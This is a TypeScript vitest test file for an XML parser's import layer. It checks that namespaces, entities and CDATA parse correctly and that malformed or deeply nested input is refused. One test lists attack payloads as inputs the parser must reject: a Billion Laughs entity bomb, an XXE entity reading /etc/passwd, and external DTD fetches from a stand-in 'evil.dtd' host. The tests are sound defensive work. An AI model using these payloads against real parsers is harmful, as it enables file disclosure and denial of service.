import { describe, expect, it } from 'vitest'
import { attr, child, descendants, parseXml, textContent, XML_DEPTH_LIMIT } from './xml'

const parse = (text: string) => parseXml(text, 'part.xml')

describe('IO-015: the import layer reads XML without a DTD', () => {
  it('IO-015: elements, attributes, namespaces, text, CDATA and the predefined entities', () => {
    const root = parse(
      '﻿<?xml version="1.0" encoding="UTF-8"?>\n<!-- fictional -->\n<a:root xmlns:a="urn:a" xmlns="urn:d" a:k="1 &amp; 2" plain=\'q\'><item>x &lt;y&gt; &#65;&#x42; &quot;&apos;</item><![CDATA[<raw & kept>]]><a:leaf/></a:root>',
    )
    expect(root).toMatchObject({ name: 'root', ns: 'urn:a' })
    expect(attr(root, 'k', 'urn:a')).toBe('1 & 2')
    expect(attr(root, 'plain')).toBe('q')
    expect(attr(root, 'k')).toBeUndefined()
    const item = child(root, 'urn:d', 'item')
    expect(textContent(item)).toBe('x <y> AB "\'')
    expect(root.children[1]).toBe('<raw & kept>')
    expect(descendants(root, 'urn:a', 'leaf')).toHaveLength(1)
    expect(attr(root, 'xmlns')).toBeUndefined()
  })

  it('IO-015: any document type declaration is refused before an entity could expand', () => {
    const attacks = [
      // Billion Laughs.
      '<?xml version="1.0"?><!DOCTYPE l [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]><l>&c;</l>',
      // An external entity (XXE).
      '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>',
      // A parameter entity reaching out.
      '<!DOCTYPE x [<!ENTITY % p SYSTEM "https://example.com/evil.dtd"> %p;]><x/>',
      '<!DOCTYPE x SYSTEM "https://example.com/x.dtd"><x/>',
      '<x><!ENTITY e "inside"></x>',
    ]
    for (const attack of attacks)
      expect(() => parse(attack), attack).toThrow(
        expect.objectContaining({ name: 'ImportError', reason: 'unsafe-archive' }),
      )
    expect(() => parse('<x>&undeclared;</x>')).toThrow(
      expect.objectContaining({ reason: 'unsafe-archive' }),
    )
  })

  it('IO-015: malformed XML is a clear refusal, never a crash', () => {
    for (const bad of [
      '',
      'text only',
      '<a>',
      '<a></b>',
      '<a/><b/>',
      '<a x="1" x="2"/>',
      '<a x=1/>',
      '<a x="1/>',
      '<a>&</a>',
      '<a>&#0;</a>',
      '<a>&#x110000;</a>',
      '<a><!-- open</a>',
      '<a><![CDATA[ open</a>',
      '<?xml version="1.0"',
      '<a>tail</a>outside',
    ])
      expect(() => parse(bad), bad).toThrow(
        expect.objectContaining({ name: 'ImportError', reason: 'unreadable' }),
      )
  })

  it('IO-015: nesting is capped, so a deep part cannot exhaust the readers', () => {
    const deep = (n: number) => `${'<a>'.repeat(n)}${'</a>'.repeat(n)}`
    expect(() => parse(deep(XML_DEPTH_LIMIT))).not.toThrow()
    expect(() => parse(deep(XML_DEPTH_LIMIT + 1))).toThrow(
      expect.objectContaining({ reason: 'unsafe-archive' }),
    )
  })
})
